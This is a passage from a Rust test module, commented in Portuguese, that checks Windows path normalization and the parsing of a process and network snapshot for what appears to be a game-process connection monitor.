            NetworkMode::Launch(p) => assert_eq!(p, PathBuf::from(r"D:\Game\a b.exe")),
            other => panic!("esperava Launch, veio {other:?}"),
        }
        assert!(matches!(parse_mode("launch:"), NetworkMode::Attach));
    }

    #[test]
    fn path_under_root_handles_verbatim_and_case() {
        assert!(path_is_under_root(
            Path::new(r"C:\Jogos\Game\jogo.exe"),
            Path::new(r"C:\Jogos\Game")
        ));
        // root canonicalizado (\\?\C:\...) e caminho do CIM sem prefixo
        assert!(path_is_under_root(
            Path::new(r"C:\Jogos\Game\jogo.exe"),
            Path::new(r"\\?\C:\Jogos\Game")
        ));
        // caminho canonicalizado e root normal
        assert!(path_is_under_root(
            Path::new(r"\\?\C:\Jogos\Game\jogo.exe"),
            Path::new(r"c:/jogos/game")
        ));
        assert!(!path_is_under_root(
            Path::new(r"C:\Jogos\Game2\jogo.exe"),
            Path::new(r"C:\Jogos\Game")
        ));
        assert!(path_is_under_root(
            Path::new(r"\\?\UNC\srv\share\jogo.exe"),
            Path::new(r"\\srv\share")
        ));
    }

    #[test]
    fn canonical_root_matches_cim_paths() {
        let root = tmp("canon");
        let game = root.join("Jogo");
        std::fs::create_dir_all(&game).unwrap();
        let exe = game.join("jogo.exe");
        std::fs::write(&exe, b"MZ").unwrap();
        let canon = game.canonicalize().unwrap();
        let snap = json!({
            "procs": [{"ProcessId": 10, "ParentProcessId": 1, "Name": "jogo.exe", "ExecutablePath": exe.canonicalize().unwrap_or_else(|_| exe.clone()).to_string_lossy()}],
            "conns": [{"OwningProcess": 10, "RemoteAddress": "203.0.113.9", "RemotePort": 443, "State": "Established"}]
        });
        let evs = parse_network_snapshot(&snap, &canon, None);
        assert_eq!(
            evs.len(),
            1,
            "processo do jogo deve ser encontrado mesmo com root canonicalizado: {}",
            canon.display()
        );
        assert!(
            !evs[0].suspicious,
            "porta comum sem PTR nao deve ser suspeita: {:?}",
            evs[0].reasons
        );
        let _ = std::fs::remove_dir_all(&root);
    }
}

